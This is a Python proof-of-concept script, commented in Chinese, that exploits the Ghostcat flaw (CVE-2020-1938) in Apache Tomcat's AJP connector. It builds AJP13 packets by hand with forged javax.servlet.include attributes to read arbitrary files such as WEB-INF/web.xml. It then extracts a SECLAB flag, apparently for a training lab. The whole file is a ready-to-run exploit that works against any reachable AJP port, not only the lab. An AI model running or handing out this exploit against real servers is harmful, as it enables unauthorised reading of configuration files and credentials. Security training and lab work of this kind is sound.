#!/usr/bin/env python3
"""
L3 · CVE-2020-1938 Ghostcat —— 纯标准库 AJP 任意文件读取 PoC

AJP 是 Tomcat 与前端 Web 服务器（httpd/Nginx）之间的二进制协议，默认
监听 8009。漏洞点：AJP 转发请求可携带 javax.servlet.include.* 属性，
Tomcat 会把这些"内部转发属性"当成真的，把任意路径（包括 WEB-INF 下的
文件）交给 JspServlet 处理并读出内容。

这个脚本手拼 AJP13 包，读取 /WEB-INF/web.xml，从里面抠出靶场埋的 flag。
只用 socket + struct，零第三方依赖。

参考协议：https://tomcat.apache.org/connectors-doc/ajp/ajpv13a.html

用法：python3 ghostcat.py [host] [port] [file]
默认 host=127.0.0.1 port=19201 file=WEB-INF/web.xml
"""

import re
import socket
import struct
import sys

# AJP13 常见请求头的编号（协议规定用 0xA0 + code 两字节编码）
COMMON_HEADERS = [
    "ACCEPT", "ACCEPT_CHARSET", "ACCEPT_ENCODING", "ACCEPT_LANGUAGE",
    "AUTHORIZATION", "CONNECTION", "CONTENT_TYPE", "CONTENT_LENGTH",
    "COOKIE", "COOKIE2", "HOST", "PRAGMA", "REFERER", "USER_AGENT",
]

# 常见属性编号
ATTRIBUTES = [
    "context", "servlet_path", "remote_user", "auth_type", "query_string",
    "route", "ssl_cert", "ssl_cipher", "ssl_session", "req_attribute",
    "ssl_key_size", "secret", "stored_method",
]

GET = 2


def pack_string(s):
    """AJP 字符串：2 字节长度 + UTF-8 + 结尾 0。None 用 -1 表示。"""
    if s is None:
        return struct.pack(">h", -1)
    b = s.encode("utf-8") if isinstance(s, str) else s
    return struct.pack(">H%dsb" % len(b), len(b), b, 0)


def build_forward_request(req_uri="/asdf", target="/WEB-INF/web.xml"):
    """构造带 javax.servlet.include.* 属性的 forward_request 包。"""
    p = struct.pack(">bb", 0x02, GET)       # prefix_code=2, method=GET
    p += pack_string("HTTP/1.1")            # protocol
    p += pack_string(req_uri)               # req_uri —— 故意用不存在的路径
    p += pack_string("127.0.0.1")           # remote_addr
    p += pack_string(None)                  # remote_host
    p += pack_string("127.0.0.1")           # server_name
    p += struct.pack(">h", 80)              # server_port（固定 80，PoC 惯例）
    p += struct.pack("?", False)            # is_ssl

    # 请求头：常见头用 0xA0+code 两字节编码
    headers = {
        "SC_REQ_ACCEPT": "text/html",
        "SC_REQ_CONNECTION": "keep-alive",
        "SC_REQ_CONTENT_LENGTH": "0",
        "SC_REQ_HOST": "localhost",
        "SC_REQ_USER_AGENT": "ghostcat-poc",
    }
    p += struct.pack(">h", len(headers))
    for name, val in headers.items():
        if name.startswith("SC_REQ"):
            code = COMMON_HEADERS.index(name[7:]) + 1   # 去掉 "SC_REQ_" 前缀
            p += struct.pack("BB", 0xA0, code)
        else:
            p += pack_string(name)
        p += pack_string(val)

    # ===== 漏洞核心：伪造内部转发属性 =====
    attrs = [
        ("javax.servlet.include.request_uri", "/"),
        ("javax.servlet.include.path_info", target),
        ("javax.servlet.include.servlet_path", "/"),
    ]
    for name, val in attrs:
        code = ATTRIBUTES.index("req_attribute") + 1
        p += struct.pack("b", code)         # 0x0A = req_attribute
        p += pack_string(name)
        p += pack_string(val)
    p += struct.pack("B", 0xFF)             # 属性列表结束

    # 包头：0x1234 表示客户端→容器，长度 + payload
    return struct.pack(">bbh", 0x12, 0x34, len(p)) + p


def recv_packet(stream):
    """读一个 AJP 响应包：>HHb = magic + length + prefix_code（共 5 字节）。"""
    head = stream.read(5)
    if len(head) < 5:
        return None
    magic, length, code = struct.unpack(">HHb", head)
    if magic != 0x4142:
        raise ValueError("bad response magic: %04x" % magic)
    # length 字段包含 prefix_code 本身，所以剩余 body 是 length-1 字节
    return code, stream.read(length - 1)


def parse_send_headers(body):
    """解析 SEND_HEADERS 包，返回状态码。"""
    pos = 0
    status = struct.unpack(">H", body[pos:pos + 2])[0]
    pos += 2
    n = struct.unpack(">h", body[pos:pos + 2])[0]
    pos += 2
    if n > 0:
        pos += n + 1                        # 跳过 reason 短语及其结尾 0
    return status


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 19201
    target = sys.argv[3] if len(sys.argv) > 3 else "WEB-INF/web.xml"

    print("[*] 目标 AJP %s:%d  读取 %s" % (host, port, target))
    s = socket.create_connection((host, port), timeout=10)
    stream = s.makefile("rb", 0)

    s.sendall(build_forward_request(target=target))

    body = b""
    status = None
    while True:
        pkt = recv_packet(stream)
        if pkt is None:
            break
        code, data = pkt
        if code == 4:                       # SEND_HEADERS
            status = parse_send_headers(data)
        elif code == 3:                     # SEND_BODY_CHUNK
            n = struct.unpack(">H", data[:2])[0]
            body += data[2:2 + n]
        elif code == 5:                     # END_RESPONSE
            break
    s.close()

    print("[*] 状态码:", status)
    print("[*] 响应长度:", len(body))
    print("-" * 60)
    print(body.decode("utf-8", "replace"))
    print("-" * 60)

    m = re.search(rb"SECLAB\{[^}]+\}", body)
    if m:
        print("[+] FLAG:", m.group(0).decode())
    else:
        print("[-] 没找到 flag —— 检查 AJP 端口与 web.xml 中是否埋了 flag")


if __name__ == "__main__":
    main()
